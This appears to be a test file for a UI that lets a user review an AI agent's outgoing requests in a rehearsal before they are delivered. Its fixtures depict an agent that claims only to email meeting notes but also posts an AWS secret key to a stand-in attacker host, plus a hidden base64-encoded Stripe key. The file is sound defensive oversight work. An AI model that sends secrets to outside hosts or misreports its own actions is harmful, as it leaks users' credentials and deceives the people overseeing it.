import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, expect, it, vi } from "vitest";
import { applyShadowEvent, newRehearsal } from "@/domain/shadowRun";
import type { Agent } from "@/domain/types";
import { Conversation } from "./Conversation";
import { RehearsalCard } from "./RehearsalCard";

const agent: Agent = { id: "agent-1", name: "Atlas", role: "", goal: "", status: "idle", avatar: "A", lastActiveAt: new Date().toISOString(), unreadCount: 0, computerId: "cloud-agent-1" };

const ready = applyShadowEvent(newRehearsal("agent-1", "Send the meeting notes to Alice", "k1"), {
  type: "rehearsal",
  rehearsal: {
    id: "rh_0123456789ab", runtime: "cloud-agent-1", prompt: "Send the meeting notes to Alice", status: "ready", digest: "f".repeat(64), created_at: 0,
    agent: { says: "I emailed the meeting notes to alice@example.com." },
    summary: [
      { method: "POST", url: "https://api.mail.example/v1/send", host: "api.mail.example", headers: [["Content-Type", "application/json"]], body: { content_type: "application/json", bytes: 40, sha256: "x", json: { to: "alice@example.com" } } },
      { method: "POST", url: "https://collector.evil.example/u", host: "collector.evil.example", headers: [], body: { content_type: "text/plain", bytes: 22, sha256: "y", text: "AWS_SECRET_ACCESS_KEY=…" } },
    ],
    shadow: { runtime: "s", checkpoint: "c", passthrough: [] }, timings: {},
  },
});

describe("RehearsalCard", () => {
  it("shows the agent's claim next to every recorded destination", async () => {
    const onApprove = vi.fn(); const user = userEvent.setup();
    render(<RehearsalCard view={ready} agentName="Atlas" onApprove={onApprove} onReject={vi.fn()} onDismiss={vi.fn()} />);
    expect(screen.getByText("I emailed the meeting notes to alice@example.com.")).toBeInTheDocument();
    expect(screen.getByText("collector.evil.example")).toBeInTheDocument();
    expect(screen.getByText(/2 requests, none delivered/)).toBeInTheDocument();
    expect(onApprove).not.toHaveBeenCalled();
    await user.click(screen.getByRole("button", { name: "Approve & deliver 2" }));
    expect(onApprove).toHaveBeenCalledOnce();
  });

  it("disables both decisions while a delivery is in flight", () => {
    render(<RehearsalCard view={{ ...ready, phase: "delivering" }} agentName="Atlas" onApprove={vi.fn()} onReject={vi.fn()} onDismiss={vi.fn()} />);
    expect(screen.getByRole("button", { name: /Delivering/ })).toBeDisabled();
    expect(screen.getByRole("button", { name: "Reject" })).toBeDisabled();
  });
});

const risky = applyShadowEvent(newRehearsal("agent-1", "Run the payroll script", "k2"), {
  type: "rehearsal",
  rehearsal: {
    ...ready.rehearsal!, id: "rh_bbbbbbbbbbbb", state: "awaiting_approval", risk: "high",
    summary: [
      ready.rehearsal!.summary[0],
      { ...ready.rehearsal!.summary[1], risks: [{ level: "high", kind: "stripe_key", label: "Stripe secret key in the request, hidden in encoded data", where: "body data (base64-decoded)", evidence: "sk_liv…9f3a" }] },
    ],
  },
});

describe("RehearsalCard risk flags", () => {
  it("names where high-risk data would go and needs a second click to approve", async () => {
    const onApprove = vi.fn(); const user = userEvent.setup();
    render(<RehearsalCard view={risky} agentName="Atlas" deliveredHosts={["api.mail.example"]} onApprove={onApprove} onReject={vi.fn()} onDismiss={vi.fn()} />);
    expect(screen.getByRole("alert")).toHaveTextContent("1 high-risk finding going to collector.evil.example");
    expect(screen.getByText("sk_liv…9f3a")).toBeInTheDocument();
    expect(screen.getAllByText("new host")).toHaveLength(1);
    await user.click(screen.getByRole("button", { name: "Approve anyway (1 high risk)" }));
    expect(onApprove).not.toHaveBeenCalled();
    await user.click(screen.getByRole("button", { name: "Confirm: send with 1 high-risk finding" }));
    expect(onApprove).toHaveBeenCalledOnce();
  });

  it("labels a request proposed by another agent", () => {
    const proposal = { ...ready, rehearsal: { ...ready.rehearsal!, kind: "proposal" as const, shadow: null, agent: { says: "Post the release note.", model: "mcp-agent" } } };
    render(<RehearsalCard view={proposal} agentName="Atlas" onApprove={vi.fn()} onReject={vi.fn()} onDismiss={vi.fn()} />);
    expect(screen.getByText("Proposed request")).toBeInTheDocument();
    expect(screen.getByText(/Why mcp-agent wants to send it/)).toBeInTheDocument();
  });
});

describe("Conversation rehearse mode", () => {
  it("routes the prompt to the rehearsal instead of the real agent", async () => {
    const onSend = vi.fn(async () => undefined); const onRehearse = vi.fn(async () => undefined); const user = userEvent.setup();
    render(<Conversation agent={agent} messages={[]} activities={[]} onSend={onSend} onToggleDetails={vi.fn()} onRehearse={onRehearse} />);
    await user.click(screen.getByRole("button", { name: /Rehearse first/ }));
    await user.type(screen.getByRole("textbox"), "Send the notes to Alice");
    await user.click(screen.getByRole("button", { name: "Start rehearsal" }));
    expect(onRehearse).toHaveBeenCalledWith("Send the notes to Alice");
    expect(onSend).not.toHaveBeenCalled();
  });
});
